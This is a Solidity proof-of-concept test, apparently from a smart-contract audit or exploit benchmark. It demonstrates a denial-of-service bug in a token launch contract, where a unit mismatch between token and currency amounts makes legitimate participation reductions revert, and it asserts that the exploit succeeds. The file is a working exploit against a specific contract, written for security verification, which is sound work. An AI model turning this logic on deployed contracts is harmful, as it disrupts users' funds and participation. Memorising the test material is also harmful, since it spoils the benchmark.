// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_191_L00_r2 is ExhibitHarness {
    bytes32 constant GROUP = "grp_price2_0000000000000000000";
    bytes32 constant UID1 = "attackerUserId0000000000000000";
    bytes32 constant UID2 = "victimUserId00000000000000000";

    function _setupGroup() internal {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 40 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cc, s);
    }

    function _participate(address user, bytes32 partId, bytes32 userId, uint256 tokenAmount) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user);
        currency.approve(address(launch), 2 * tokenAmount); // price 2
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _update(address user, bytes32 prevId, bytes32 newId, bytes32 userId, uint256 newTokenAmount)
        internal
        returns (bool ok)
    {
        UpdateParticipationRequest memory r = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.prank(user);
        try launch.updateParticipation(r, sig) { ok = true; } catch { ok = false; }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupGroup();

        // victim user2 participates with 50 tokens (100 currency)
        _participate(user2, "part_victim_000000000000000000", UID2, 50 * 10 ** launch.tokenDecimals());

        // probe before: a fresh legitimate update (increase) succeeds
        vm.prank(user2);
        (bool okBefore,) = address(launch).call("");
        okBefore = _update(user2, "part_victim_000000000000000000", "part_victim_upd1_00000000000", UID2, 60 * 10 ** launch.tokenDecimals());
        _probe("legit_update", address(launch), abi.encodeCall(Launch.updateParticipation, (_dummyUpdate(user2), "")));
        assertTrue(okBefore, "probe before failed");

        // attacker participates with 50 tokens (100 currency), map stores 50 (token units)
        _attacker(user1);
        _participate(user1, "part_attacker_00000000000000000", UID1, 50 * 10 ** launch.tokenDecimals());

        // fresh legitimate update by attacker: reduce 50 -> 40 tokens (refund 20 currency).
        // Vulnerable check: 50 (tokens) - 20 (currency) = 30 < min 40 -> reverts.
        bool okAfter = _update(
            user1,
            "part_attacker_00000000000000000",
            "part_attacker_upd_00000000000",
            UID1,
            40 * 10 ** launch.tokenDecimals()
        );
        _probe("legit_update", address(launch), abi.encodeCall(Launch.updateParticipation, (_dummyUpdate(user1), "")));
        assertTrue(!okAfter, "legitimate reduction update was not blocked (no DoS)");
    }

    function _dummyUpdate(address user) internal view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: "part_attacker_00000000000000000",
            newLaunchParticipationId: "part_attacker_upd_00000000000",
            userId: UID1,
            userAddress: user,
            tokenAmount: 40 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
